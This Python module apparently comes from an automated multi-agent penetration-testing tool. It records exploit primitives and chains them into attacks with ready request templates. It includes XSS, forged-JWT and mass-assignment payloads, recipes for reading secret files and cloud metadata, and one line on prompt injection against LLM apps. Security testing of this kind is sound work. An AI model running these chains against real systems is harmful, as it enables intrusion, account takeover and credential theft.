"""Shared Exploit Primitive & Leaked-Identifier Blackboard.

Allows discovery and recon agents to publish low-severity building blocks
(leaked UUIDs, tokens, open redirects, CSPT sinks, LFI file-read primitives,
CORS reflections, mass-assignment fields) so validation and exploitation
subagents can chain them into high-impact vulnerabilities.
Mirrored to ``{state_dir}/primitives.json``.
"""

from __future__ import annotations

import json
import logging
import re
import tempfile
import threading
import uuid
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import httpx
from agents import function_tool


logger = logging.getLogger(__name__)

VALID_PRIMITIVE_TYPES: frozenset[str] = frozenset(
    {
        "leaked_uuid",
        "leaked_token",
        "leaked_secret",
        "open_redirect",
        "cspt_sink",
        "file_read_primitive",
        "lfi_readable_file",
        "cors_reflection",
        "mass_assignment_field",
        "ssrf_sink",
        "origin_ip_discovered",
        "bfla_endpoint",
        "workflow_anomaly",
        "cache_poisoning",
        "crypto_padding_oracle",
        "csrf_bypass",
        "header_injection",
        "host_header_poisoning",
        "request_smuggling_socket",
        "deserialization_sink",
        "file_upload_sink",
        "ldap_injection",
        "nosql_operator_injection",
        "prototype_pollution",
        "race_condition",
        "argument_injection_primitive",
        "semantic_parser_differential",
        "shadow_api_endpoint",
        "subdomain_takeover",
        "compromised_credential",
        "xss_sink",
        "prompt_injection_sink",
        "acl_path_bypass",
        "waf_bypass_vector",
        "schema_oracle_disclosure",
        "jwt_authentication_bypass",
        "mfa_bypass",
        "mfa_rate_limit_absence",
        "unrestricted_file_upload",
        "sqli_endpoint",
        "rce_sink",
        "other",
    }
)

# Capability Taxonomy for Multi-Hop State Graph Traversal
CAP_UNAUTHENTICATED = "cap:unauthenticated"
CAP_USER_UUID = "cap:user_uuid"
CAP_LOW_PRIV_TOKEN = "cap:low_priv_token"  # noqa: S105
CAP_ADMIN_SECRET = "cap:admin_secret"  # noqa: S105
CAP_ADMIN_TOKEN = "cap:admin_token"  # noqa: S105
CAP_CSPT_TRAVERSAL = "cap:cspt_traversal"
CAP_SSRF_INTERNAL = "cap:ssrf_internal"
CAP_ARBITRARY_FILE_READ = "cap:arbitrary_file_read"
CAP_PROTOTYPE_POLLUTION = "cap:prototype_pollution"
CAP_CACHE_POISONED = "cap:cache_poisoned"
CAP_FILE_UPLOAD = "cap:file_upload"
CAP_XSS_STORED = "cap:xss_stored"
CAP_XSS_DOM = "cap:xss_dom"
CAP_CSRF_BYPASS = "cap:csrf_bypass"
CAP_OPEN_REDIRECT = "cap:open_redirect"
CAP_RCE = "cap:rce"
CAP_ACCOUNT_TAKEOVER = "cap:account_takeover"
CAP_DATA_EXFILTRATION = "cap:data_exfiltration"
CAP_ACL_BYPASS = "cap:acl_bypass"
CAP_SHADOW_API_ACCESS = "cap:shadow_api_access"
CAP_CONCURRENCY_DESYNC = "cap:concurrency_desync"

PRIMITIVE_GRAPH_RULES: dict[str, dict[str, Any]] = {
    "leaked_uuid": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_USER_UUID],
        "action": "Harvest victim user or tenant UUID",
    },
    "leaked_token": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_LOW_PRIV_TOKEN],
        "action": "Replay captured token/session",
    },
    "leaked_secret": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_ADMIN_SECRET],
        "action": "Recover cryptographic secret or API signing key",
    },
    "file_read_primitive": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_ARBITRARY_FILE_READ, CAP_ADMIN_SECRET],
        "action": "Read server configuration or secret files via LFI",
    },
    "lfi_readable_file": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_ARBITRARY_FILE_READ, CAP_ADMIN_SECRET],
        "action": "Read server configuration or secret files via LFI",
    },
    "open_redirect": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_OPEN_REDIRECT],
        "action": "Induce client or server redirect to arbitrary target",
    },
    "cspt_sink": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_CSPT_TRAVERSAL],
        "action": "Traverse client-side fetch/XHR path",
    },
    "cors_reflection": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_DATA_EXFILTRATION, CAP_USER_UUID],
        "action": "Exfiltrate private cross-origin response data",
    },
    "csrf_bypass": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_CSRF_BYPASS],
        "action": "Bypass cross-site request forgery protections",
    },
    "prototype_pollution": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_PROTOTYPE_POLLUTION],
        "action": "Pollute JavaScript Object prototype",
    },
    "cache_poisoning": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_CACHE_POISONED],
        "action": "Poison reverse proxy/CDN cache with unkeyed inputs",
    },
    "file_upload_sink": {
        "consumes": [CAP_LOW_PRIV_TOKEN, CAP_UNAUTHENTICATED],
        "produces": [CAP_FILE_UPLOAD],
        "action": "Upload arbitrary or polyglot file payload",
    },
    "semantic_parser_differential": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_ACL_BYPASS],
        "action": "Bypass gateway ACL via path parser disparity",
    },
    "acl_path_bypass": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_ACL_BYPASS],
        "action": "Bypass gateway ACL via normalized path traversal",
    },
    "shadow_api_endpoint": {
        "consumes": [CAP_UNAUTHENTICATED, CAP_USER_UUID],
        "produces": [CAP_SHADOW_API_ACCESS, CAP_LOW_PRIV_TOKEN],
        "action": "Probe deprecated shadow API route with victim identifier",
    },
    "race_condition": {
        "consumes": [CAP_LOW_PRIV_TOKEN, CAP_UNAUTHENTICATED],
        "produces": [CAP_CONCURRENCY_DESYNC],
        "action": "Execute concurrency burst against state mutation",
    },
    "jwt_authentication_bypass": {
        "consumes": [CAP_ADMIN_SECRET],
        "produces": [CAP_ADMIN_TOKEN],
        "action": "Forge administrative JWT token using recovered secret",
    },
    "compromised_credential": {
        "consumes": [CAP_UNAUTHENTICATED],
        "produces": [CAP_ADMIN_TOKEN, CAP_LOW_PRIV_TOKEN],
        "action": "Authenticate with compromised user/admin credentials",
    },
    "bfla_endpoint": {
        "consumes": [
            CAP_LOW_PRIV_TOKEN,
            CAP_ADMIN_TOKEN,
            CAP_USER_UUID,
            CAP_ACL_BYPASS,
            CAP_SHADOW_API_ACCESS,
            CAP_CSRF_BYPASS,
        ],
        "produces": [CAP_ACCOUNT_TAKEOVER, CAP_DATA_EXFILTRATION],
        "terminal_severity": "critical",
        "action": "Execute privileged administrative mutation or cross-tenant query",
    },
    "ssrf_sink": {
        "consumes": [CAP_OPEN_REDIRECT, CAP_CSPT_TRAVERSAL, CAP_UNAUTHENTICATED],
        "produces": [CAP_SSRF_INTERNAL, CAP_ADMIN_SECRET],
        "terminal_severity": "critical",
        "action": "Trigger server-side fetch targeting cloud metadata or internal network",
    },
    "xss_sink": {
        "consumes": [
            CAP_CSPT_TRAVERSAL,
            CAP_PROTOTYPE_POLLUTION,
            CAP_FILE_UPLOAD,
            CAP_CACHE_POISONED,
            CAP_UNAUTHENTICATED,
        ],
        "produces": [CAP_XSS_DOM, CAP_XSS_STORED, CAP_ACCOUNT_TAKEOVER],
        "terminal_severity": "high",
        "action": "Inject payload into unescaped client DOM sink",
    },
    "rce_sink": {
        "consumes": [
            CAP_ADMIN_TOKEN,
            CAP_ADMIN_SECRET,
            CAP_FILE_UPLOAD,
            CAP_ARBITRARY_FILE_READ,
            CAP_SSRF_INTERNAL,
        ],
        "produces": [CAP_RCE],
        "terminal_severity": "critical",
        "action": "Execute arbitrary operating system commands",
    },
    "deserialization_sink": {
        "consumes": [CAP_ADMIN_SECRET, CAP_LOW_PRIV_TOKEN, CAP_UNAUTHENTICATED],
        "produces": [CAP_RCE],
        "terminal_severity": "critical",
        "action": "Deliver serialized gadget payload to gain RCE",
    },
}

_CHAIN_SUGGESTIONS: dict[str, list[str]] = {
    "origin_ip_discovered": [
        "Send requests directly to https://<origin_ip>/ with `Host: <target_domain>` "
        "to bypass CDN/WAF rules and rate limits.",
        "Check if administrative, internal, or debug endpoints are directly reachable "
        "without edge WAF inspection.",
    ],
    "leaked_uuid": [
        "Supply this leaked UUID to IDOR/BOLA tests on object endpoints "
        "(satisfies attacker-acquisition proof).",
        "Test password-reset, profile-update, or order-lookup endpoints with this victim UUID.",
    ],
    "leaked_token": [
        "Replay this token against authenticated API endpoints or exchange it for a session.",
        "Inspect token claims/entropy and test whether it remains valid after logout or rotation.",
    ],
    "leaked_secret": [
        "Use leaked secret/key to sign forged session cookies (Flask/Rails/Express) or JWT tokens.",
        "Test leaked API credentials against internal/cloud endpoints or third-party integrations.",
    ],
    "open_redirect": [
        "Chain with OAuth/OIDC `redirect_uri` or `state` parameter to exfiltrate auth codes.",
        "Chain with server-side URL fetchers (SSRF) to bypass allowlists via HTTP 302 redirect.",
        "Chain with Client-Side Path Traversal (CSPT) to redirect browser `fetch()` calls.",
    ],
    "cspt_sink": [
        "CSPT-to-CSRF: Traverse path (`../../api/admin/...`) in state-changing browser `fetch`.",
        "CSPT-to-XSS: Traverse a GET `fetch` sink that renders JSON/HTML into the DOM.",
    ],
    "file_read_primitive": [
        "Read `/proc/self/environ`, `.env`, or `settings.py` to extract signing keys.",
        "Read application source files to uncover hidden admin routes and deserialization sinks.",
    ],
    "lfi_readable_file": [
        "Read `/proc/self/environ`, `.env`, or configuration files to extract signing keys.",
        (
            "Chain with secret recovery for forged administrative session cookies or "
            "deserialization RCE."
        ),
    ],
    "cors_reflection": [
        "Verify whether `Access-Control-Allow-Credentials: true` accompanies origin reflection.",
    ],
    "mass_assignment_field": [
        "Inject discovered model property (`role`, `is_admin`, `tenant_id`) into write requests.",
    ],
    "ssrf_sink": [
        "Probe cloud metadata (`169.254.169.254`), internal ports, or protocol wrappers.",
    ],
    "bfla_endpoint": [
        "Send requests using unprivileged user tokens (`user_a`) to privileged admin routes.",
        "Test vertical privilege escalation or role manipulation without admin credentials.",
    ],
    "workflow_anomaly": [
        "Test multi-step state machine bypass: execute payment/fulfillment step before auth.",
        "Test parameter tampering between workflow steps (e.g. price, quantity, coupon reuse).",
    ],
    "cache_poisoning": [
        "Inject unkeyed headers (`X-Forwarded-Host`, `X-Original-URL`) to store poisoned cache.",
        "Chain with stored XSS or defacement targeting cached responses for all visitors.",
    ],
    "crypto_padding_oracle": [
        "Execute CBC padding oracle decryption or bit-flipping to decrypt or forge tokens.",
        "Chain with authentication bypass or privileged cookie manipulation.",
    ],
    "csrf_bypass": [
        "Test state-changing requests without CSRF tokens or with stripped anti-CSRF headers.",
        "Chain with CSPT or open redirect to forge victim actions across origins.",
    ],
    "header_injection": [
        "Inject CRLF (`\\r\\n`) characters to set arbitrary response headers or split responses.",
        "Chain with cache poisoning, cross-site scripting, or cookie tossing.",
    ],
    "host_header_poisoning": [
        "Manipulate `Host` or `X-Forwarded-Host` during password resets to hijack reset links.",
        "Chain with web cache poisoning or SSRF via reverse proxy routing.",
    ],
    "request_smuggling_socket": [
        "Exploit CL.TE / TE.CL desync to poison front-end pipeline sockets or steal requests.",
        "Chain with credential capture or administrative route bypass.",
    ],
    "deserialization_sink": [
        "Craft serialized gadget payloads (ysoserial, py-pickle) for remote code execution.",
        "Chain with internal service compromise or persistence.",
    ],
    "file_upload_sink": [
        "Upload executable web shells, polyglot scripts, or SVG files to gain RCE or stored XSS.",
        "Test extension bypass, MIME sniffing, and directory traversal during file upload.",
    ],
    "ldap_injection": [
        "Inject LDAP filter wildcards or operators (`*`, `)(|`) to bypass authentication.",
        "Chain with administrative login bypass or sensitive user attribute enumeration.",
    ],
    "nosql_operator_injection": [
        "Inject NoSQL query operators (`$gt`, `$ne`, `$where`) to bypass auth or extract data.",
        "Chain with database exfiltration or password reset token extraction.",
    ],
    "prototype_pollution": [
        "Inject `__proto__` or `constructor.prototype` properties to pollute Object prototypes.",
        "Chain with client-side DOM XSS gadgets or server-side denial-of-service / RCE.",
    ],
    "race_condition": [
        "Execute synchronized HTTP/2 single-packet bursts to double-spend or bypass limits.",
        "Test TOCTOU race windows on coupon redemption, gift cards, or invite acceptance.",
    ],
    "argument_injection_primitive": [
        "Inject command-line flags (`--output`, `--eval`, `-o`) into underlying system tools.",
        "Chain with arbitrary file write or remote code execution.",
    ],
    "semantic_parser_differential": [
        "Exploit differences between edge reverse proxy and backend server URL parsing.",
        "Chain with WAF/auth-rule bypass to reach internal microservices.",
    ],
    "shadow_api_endpoint": [
        "Test deprecated API versions (`/v1/`) with outdated auth checks or known regressions.",
        "Chain with IDOR, BFLA, or parameter injection against older backend handlers.",
    ],
    "subdomain_takeover": [
        "Verify dangling CNAME or DNS record pointing to unclaimed third-party cloud service.",
        "Claim the cloud asset to execute stored XSS or session hijacking under target domain.",
    ],
    "compromised_credential": [
        "Replay discovered credentials against admin portals, API endpoints, SSH, or SSO.",
        "Chain with BFLA or sensitive configuration export.",
    ],
    "xss_sink": [
        "Craft DOM or stored XSS payloads targeting sinks (`innerHTML`, `eval`, `document.write`).",
        "Chain with session token exfiltration, CSRF bypass, or credential harvesting.",
    ],
    "prompt_injection_sink": [
        "Inject adversarial instructions into LLM application inputs to override system prompts.",
        "Chain with unauthorized tool invocation or server-side credential disclosure.",
    ],
    "acl_path_bypass": [
        "Replay privileged/admin operations using confirmed path normalization or proxy headers.",
        "Chain with BOLA/IDOR or mass assignment to escalate privileges behind the gate.",
    ],
    "waf_bypass_vector": [
        "Deliver SQLi, RCE, or SSTI payloads through confirmed zonal transmutation or encoding.",
        "Chain with blind injection or OAST callback triggers.",
    ],
    "schema_oracle_disclosure": [
        "Use disclosed required fields and data types to construct valid API mutations.",
        "Probe newly uncovered model attributes for Mass Assignment (CWE-915).",
    ],
}

_primitives_storage: dict[str, dict[str, Any]] = {}
_primitive_links: dict[str, list[dict[str, Any]]] = {}
_workflow_states: dict[str, list[dict[str, Any]]] = {}
_synthesized_chains_storage: dict[str, dict[str, Any]] = {}
_chain_executions_storage: dict[str, dict[str, Any]] = {}
_primitives_lock = threading.RLock()
_primitives_path: Path | None = None


def clear_primitives() -> None:
    """Clear all stored primitives, links, workflow states, and synthesized chains."""
    with _primitives_lock:
        _primitives_storage.clear()
        _primitive_links.clear()
        _workflow_states.clear()
        _synthesized_chains_storage.clear()
        _chain_executions_storage.clear()


def hydrate_primitives_from_disk(state_dir: Path) -> None:
    """Point the primitives blackboard at ``state_dir/primitives.json`` and load entries."""
    global _primitives_path  # noqa: PLW0603
    _primitives_path = state_dir / "primitives.json"
    with _primitives_lock:
        _primitives_storage.clear()
        _primitive_links.clear()
        _workflow_states.clear()
        _synthesized_chains_storage.clear()
        _chain_executions_storage.clear()
        if not _primitives_path.exists():
            return
        try:
            data = json.loads(_primitives_path.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            logger.exception(
                "primitives.json at %s is unreadable; starting with empty store",
                _primitives_path,
            )
            return
        if not isinstance(data, dict):
            return
        raw_prims = data.get("primitives", data)
        if isinstance(raw_prims, dict):
            _primitives_storage.update(
                {
                    pid: entry
                    for pid, entry in raw_prims.items()
                    if isinstance(pid, str) and isinstance(entry, dict)
                }
            )
        raw_links = data.get("links", {})
        if isinstance(raw_links, dict):
            _primitive_links.update(
                {
                    lid: list(entries)
                    for lid, entries in raw_links.items()
                    if isinstance(lid, str) and isinstance(entries, list)
                }
            )
        raw_wf = data.get("workflow_states", {})
        if isinstance(raw_wf, dict):
            _workflow_states.update(
                {
                    k: list(v)
                    for k, v in raw_wf.items()
                    if isinstance(k, str) and isinstance(v, list)
                }
            )
        logger.info(
            "primitives hydrated from %s (%d entr(ies), %d workflow(s))",
            _primitives_path,
            len(_primitives_storage),
            len(_workflow_states),
        )


def _persist_locked() -> None:
    """Mirror the primitives blackboard to disk. Callers must hold ``_primitives_lock``."""
    path = _primitives_path
    if path is None:
        return
    try:
        payload = json.dumps(
            {
                "primitives": _primitives_storage,
                "links": _primitive_links,
                "workflow_states": _workflow_states,
            },
            ensure_ascii=False,
            default=str,
        )
        path.parent.mkdir(parents=True, exist_ok=True)
        with tempfile.NamedTemporaryFile(
            mode="w",
            encoding="utf-8",
            dir=str(path.parent),
            prefix=f".{path.name}.",
            suffix=".tmp",
            delete=False,
        ) as tmp:
            tmp.write(payload)
            tmp_path = Path(tmp.name)
        tmp_path.replace(path)
    except OSError:
        logger.exception("primitives persist to %s failed", path)


def get_primitives_snapshot() -> dict[str, dict[str, Any]]:
    """Return a copy of all recorded primitives."""
    with _primitives_lock:
        return {k: dict(v) for k, v in _primitives_storage.items()}


def add_primitive(
    primitive_type: str,
    value: str,
    source_surface: str,
    description: str,
    http_exchange_id: str | None = None,
) -> dict[str, Any]:
    """Record a primitive on the blackboard (Python API)."""
    ptype = (primitive_type or "").strip().lower()
    if ptype not in VALID_PRIMITIVE_TYPES:
        valid_str = ", ".join(sorted(VALID_PRIMITIVE_TYPES))
        return {
            "success": False,
            "error": f"Invalid primitive_type '{primitive_type}'. Valid types: {valid_str}",
        }
    val = (value or "").strip()
    surface = (source_surface or "").strip()
    desc = (description or "").strip()
    if not val or not surface or not desc:
        return {
            "success": False,
            "error": "value, source_surface, and description are required and cannot be empty",
        }

    prim_id = f"prim-{uuid.uuid4().hex[:6]}"
    now = datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S UTC")
    suggestions = _CHAIN_SUGGESTIONS.get(
        ptype,
        ["Evaluate how this primitive can be chained with other surfaces."],
    )

    record: dict[str, Any] = {
        "id": prim_id,
        "primitive_type": ptype,
        "value": val,
        "source_surface": surface,
        "description": desc,
        "http_exchange_id": (http_exchange_id or "").strip() or None,
        "chain_suggestions": suggestions,
        "created_at": now,
    }
    with _primitives_lock:
        _primitives_storage[prim_id] = record
        _persist_locked()

    # Automatically synthesize attack chains for the newly added primitive
    new_chains = _synthesize_chains_internal(focus_primitive_id=prim_id)
    high_critical = [c for c in new_chains if c.get("target_severity") in {"critical", "high"}]

    return {
        "success": True,
        "primitive_id": prim_id,
        "primitive": record,
        "chain_suggestions": suggestions,
        "synthesized_chains": new_chains,
        "unlocked_high_impact_chains": high_critical,
    }


@function_tool(strict_mode=False)
def record_primitive(
    primitive_type: str,
    value: str,
    source_surface: str,
    description: str,
    http_exchange_id: str | None = None,
) -> str:
    """Record a reusable exploit primitive or leaked identifier on the shared blackboard.

    Use this whenever you discover a building block that is not a standalone
    high-severity vulnerability by itself, or that other agents need for chaining:
    leaked user/object UUIDs, tokens, secrets, open redirects, CSPT sinks,
    file-read primitives, CORS reflections, or mass-assignment fields.

    Args:
        primitive_type: Category of primitive (``leaked_uuid``, ``leaked_token``,
            ``leaked_secret``, ``open_redirect``, ``cspt_sink``, ``file_read_primitive``,
            ``cors_reflection``, ``mass_assignment_field``, ``ssrf_sink``, or ``other``).
        value: Exact artifact value (e.g. the leaked UUID string, redirect URL parameter,
            secret key, or sink expression).
        source_surface: Endpoint, URL, or file:line where the primitive was discovered.
        description: How the primitive is triggered or how another agent can acquire it.
        http_exchange_id: Optional Caido request ID demonstrating the primitive.
    """
    return json.dumps(
        add_primitive(
            primitive_type=primitive_type,
            value=value,
            source_surface=source_surface,
            description=description,
            http_exchange_id=http_exchange_id,
        )
    )


@function_tool(strict_mode=False)
def list_primitives(
    primitive_type: str | None = None,
    surface_filter: str | None = None,
) -> str:
    """List recorded exploit primitives and leaked identifiers from the shared blackboard.

    Call this before ruling out UUID-based IDORs or when looking for building blocks
    to chain into higher-impact exploits (e.g. open redirects for SSRF/OAuth, leaked
    UUIDs/tokens, CSPT sinks, or leaked secrets).

    Args:
        primitive_type: Optional filter by category (e.g. ``leaked_uuid``, ``open_redirect``).
        surface_filter: Optional substring to filter by ``source_surface`` or ``value``.
    """
    with _primitives_lock:
        items = [dict(p) for p in _primitives_storage.values()]
    if primitive_type and primitive_type.strip():
        target_type = primitive_type.strip().lower()
        items = [p for p in items if p.get("primitive_type") == target_type]
    if surface_filter and surface_filter.strip():
        sub = surface_filter.strip().lower()
        items = [
            p
            for p in items
            if sub in str(p.get("source_surface") or "").lower()
            or sub in str(p.get("value") or "").lower()
        ]
    items.sort(key=lambda p: str(p.get("created_at") or ""))
    return json.dumps(
        {
            "success": True,
            "total_count": len(items),
            "primitives": items,
        }
    )


def _build_bound_templates_for_primitives(
    primitives: list[dict[str, Any]],
    chain_type: str,
) -> list[dict[str, Any]]:
    templates: list[dict[str, Any]] = []

    for idx, p in enumerate(primitives, start=1):
        ptype = str(p.get("primitive_type", "other"))
        surface = str(p.get("source_surface") or "/").strip()
        pid = str(p.get("id") or f"prim-{idx}")

        method = "GET"
        headers: dict[str, str] = {"User-Agent": "Metis-Security-Scanner/1.0"}
        body: dict[str, Any] | str | None = None
        extract: dict[str, str] = {}
        oracle: dict[str, Any] = {"expected_status": [200, 201, 204]}

        if ptype in ("leaked_uuid", "schema_oracle_disclosure"):
            method = "GET"
            extract["extracted_uuid"] = "regex:([0-9a-fA-F-]{36}|usr_[a-zA-Z0-9]+)"
            oracle["expected_status"] = [200]
        elif ptype in ("leaked_token", "compromised_credential"):
            method = "GET"
            extract["auth_token"] = r"regex:(?:Bearer\s+|token=)([A-Za-z0-9._~+/-]+)"  # noqa: S105
            oracle["expected_status"] = [200]
        elif ptype in ("file_read_primitive", "lfi_readable_file"):
            method = "GET"
            extract["recovered_secret"] = (
                r"regex:(?:SECRET_KEY|APP_KEY|JWT_SECRET)\s*=\s*['\"]([^'\"]+)['\"]"  # noqa: S105
            )
            oracle["contains"] = ["SECRET", "KEY", "TOKEN", "root:x:"]
        elif ptype == "jwt_authentication_bypass":
            method = "POST"
            headers["Content-Type"] = "application/json"
            body = {"alg": "none", "role": "admin"}
            extract["auth_token"] = "regex:(eyJ[A-Za-z0-9._-]+)"  # noqa: S105
            oracle["expected_status"] = [200, 201]
        elif ptype == "bfla_endpoint":
            method = "POST"
            headers["Authorization"] = "Bearer {{auth_token}}"
            headers["Content-Type"] = "application/json"
            target_endpoint = surface
            if "{" in target_endpoint:
                target_endpoint = re.sub(
                    r"\{[a-zA-Z0-9_]*id[a-zA-Z0-9_]*\}",
                    "{{extracted_uuid}}",
                    target_endpoint,
                    flags=re.IGNORECASE,
                )
            surface = target_endpoint
            body = {"role": "admin", "is_admin": True}
            oracle["expected_status"] = [200, 201, 204]
        elif ptype == "shadow_api_endpoint":
            method = "GET"
            headers["Authorization"] = "Bearer {{auth_token}}"
            target_endpoint = surface
            if "{" in target_endpoint:
                target_endpoint = re.sub(
                    r"\{[a-zA-Z0-9_]*id[a-zA-Z0-9_]*\}",
                    "{{extracted_uuid}}",
                    target_endpoint,
                    flags=re.IGNORECASE,
                )
            surface = target_endpoint
            extract["auth_token"] = r"regex:(?:token|session)['\"]\s*:\s*['\"]([^'\"]+)['\"]"  # noqa: S105
            oracle["expected_status"] = [200, 201]
        elif ptype == "cspt_sink":
            method = "GET"
            surface = f"{surface}#../../api/admin/action"
            oracle["expected_status"] = [200]
        elif ptype == "open_redirect":
            method = "GET"
            oracle["expected_status"] = [301, 302, 307, 308]
        elif ptype == "file_upload_sink":
            method = "POST"
            headers["Content-Type"] = "multipart/form-data"
            body = {"file": "<svg onload=alert(document.domain)>", "filename": "avatar.svg"}
            oracle["expected_status"] = [200, 201]
        elif ptype == "ssrf_sink":
            method = "GET"
            oracle["contains"] = ["ami-id", "instance-id", "latest", "meta-data"]

        templates.append({
            "step_number": idx,
            "primitive_id": pid,
            "primitive_type": ptype,
            "endpoint": surface,
            "method": method,
            "headers": headers,
            "body": body,
            "extract_variables": extract,
            "oracle": oracle,
            "description": f"Step {idx}: Exploit {ptype} at '{surface}'",
        })

    return templates


def _build_chain_candidate(
    *,
    chain_type: str,
    title: str,
    target_severity: str,
    primitives: list[dict[str, Any]],
    steps: list[str],
    verification_oracle: str,
    recommended_skills: list[str],
    bound_request_templates: list[dict[str, Any]] | None = None,
    hop_count: int | None = None,
) -> dict[str, Any]:
    templates = bound_request_templates
    if templates is None:
        templates = _build_bound_templates_for_primitives(primitives, chain_type)

    hops = hop_count if hop_count is not None else max(len(primitives), 1)
    return {
        "chain_id": f"chain-{uuid.uuid4().hex[:6]}",
        "chain_type": chain_type,
        "title": title,
        "target_severity": target_severity,
        "hop_count": hops,
        "primitives_involved": [p["id"] for p in primitives if "id" in p],
        "primitives_summary": [
            f"[{p.get('id', 'prim')}] {p.get('primitive_type')}: {p.get('value')} at {p.get('source_surface')}"
            for p in primitives
        ],
        "execution_steps": steps,
        "bound_request_templates": templates,
        "verification_oracle": verification_oracle,
        "recommended_skills": recommended_skills,
    }


def _synthesize_redirect_chains(
    redirects: list[dict[str, Any]],
    ssrf_sinks: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = []
    for red in redirects:
        red_url = red.get("value", "")
        for ssrf in ssrf_sinks:
            ssrf_target = ssrf.get("source_surface", "")
            chains.append(
                _build_chain_candidate(
                    chain_type="open_redirect_to_ssrf_bypass",
                    title="Open Redirect -> SSRF Bypass (Cloud Metadata / Internal Pivot)",
                    target_severity="critical",
                    primitives=[red, ssrf],
                    steps=[
                        f"1. Target SSRF sink at '{ssrf_target}' validates domain allowlist.",
                        f"2. Feed open redirect '{red_url}' pointing to "
                        "'http://169.254.169.254/latest/meta-data/' into SSRF sink.",
                        "3. Server validates initial domain, follows HTTP 302 redirect internally, "
                        "and bypasses egress allowlist.",
                        "4. Inspect reflected response or OOB callback for cloud IAM credentials.",
                    ],
                    verification_oracle=(
                        "Response reflects cloud metadata tokens or internal service response."
                    ),
                    recommended_skills=["attack_chaining", "ssrf", "open_redirect"],
                )
            )
        chains.append(
            _build_chain_candidate(
                chain_type="open_redirect_to_oauth_token_theft",
                title="Open Redirect -> OAuth/OIDC Code Theft (Account Takeover)",
                target_severity="critical",
                primitives=[red],
                steps=[
                    f"1. Target OAuth authorization endpoint using redirect '{red_url}'.",
                    "2. Construct OAuth authorize request setting redirect_uri to the open "
                    "redirect URL with attacker callback destination.",
                    "3. Induce auth; server validates domain prefix and redirects "
                    "code to attacker.",
                ],
                verification_oracle=(
                    "Authorization code or token delivered to attacker callback listener."
                ),
                recommended_skills=["attack_chaining", "open_redirect", "authentication_jwt"],
            )
        )
    return chains


def _synthesize_uuid_and_secret_chains(
    uuids: list[dict[str, Any]],
    secrets: list[dict[str, Any]],
    files: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = [
        _build_chain_candidate(
            chain_type="leaked_uuid_to_idor_exploitation",
            title="Leaked UUID/Identifier -> IDOR/BOLA Data Access & Privilege Escalation",
            target_severity="high",
            primitives=[uid],
            steps=[
                f"1. Extract victim/tenant UUID '{uid.get('value')}' from "
                f"'{uid.get('source_surface')}'.",
                "2. Authenticate as a different user (user_a or unprivileged principal).",
                f"3. Probe object endpoints (/api/orders/{uid.get('value')}, "
                f"/api/users/{uid.get('value')}/profile) replacing ID with victim UUID.",
                "4. Verify unauthorized cross-tenant data access or modification.",
            ],
            verification_oracle=(
                "Endpoint returns 200 OK with victim private data instead of 401/403/404."
            ),
            recommended_skills=[
                "attack_chaining",
                "idor",
                "broken_function_level_authorization",
            ],
        )
        for uid in uuids
    ]
    chains.extend(
        _build_chain_candidate(
            chain_type="lfi_to_secret_recovery_and_rce",
            title="Arbitrary File Read (LFI) -> Secret Key Recovery & RCE/Admin ATO",
            target_severity="critical",
            primitives=[fil],
            steps=[
                f"1. Exploit file read primitive at '{fil.get('source_surface')}' to read "
                "configuration files (/proc/self/environ, .env, settings.py, appsettings.json).",
                "2. Extract framework SECRET_KEY, database credentials, or JWT signing keys.",
                "3. Forge administrator session cookie or sign serialized payload.",
                "4. Send forged token to admin endpoints to gain RCE or administrative takeover.",
            ],
            verification_oracle=(
                "Administrative endpoints accept forged signature; or code execution verified."
            ),
            recommended_skills=["attack_chaining", "path_traversal_lfi_rfi", "rce"],
        )
        for fil in files
    )
    chains.extend(
        _build_chain_candidate(
            chain_type="leaked_secret_to_session_forgery",
            title="Leaked Secret/API Key -> Session Forgery & Elevated Access",
            target_severity="critical",
            primitives=[sec],
            steps=[
                f"1. Acquire leaked secret key from '{sec.get('source_surface')}'.",
                "2. Sign administrative session cookie or JWT token using recovered secret.",
                "3. Send request to privileged API endpoints with forged token.",
            ],
            verification_oracle=(
                "Privileged API accepts forged token and returns administrative data."
            ),
            recommended_skills=["attack_chaining", "authentication_jwt"],
        )
        for sec in secrets
    )
    return chains


def _synthesize_misc_chains(
    cors: list[dict[str, Any]],
    mass: list[dict[str, Any]],
    cspt: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = [
        _build_chain_candidate(
            chain_type="cors_to_sensitive_data_exfiltration",
            title="CORS Origin Reflection -> Cross-Origin Sensitive Data Exfiltration",
            target_severity="high",
            primitives=[c],
            steps=[
                f"1. Verify CORS reflection with ACAC: true at '{c.get('source_surface')}'.",
                "2. Host cross-origin HTML page with JavaScript issuing fetch() with "
                "credentials: 'include'.",
                "3. Exfiltrate private JSON/user data to attacker origin.",
            ],
            verification_oracle=("Cross-origin browser fetch reads authenticated response body."),
            recommended_skills=["attack_chaining", "cors_misconfiguration"],
        )
        for c in cors
    ]
    chains.extend(
        _build_chain_candidate(
            chain_type="mass_assignment_to_privilege_escalation",
            title="Mass Assignment Parameter Injection -> Vertical Privilege Escalation",
            target_severity="critical",
            primitives=[m],
            steps=[
                f"1. Inject hidden property '{m.get('value')}' into user registration or "
                "profile update payload.",
                "2. Submit state mutation with elevated value (e.g. true or 'admin').",
                "3. Verify user account gains administrative role.",
            ],
            verification_oracle=(
                "User profile updates role to admin or gains access to admin dashboards."
            ),
            recommended_skills=["attack_chaining", "mass_assignment"],
        )
        for m in mass
    )
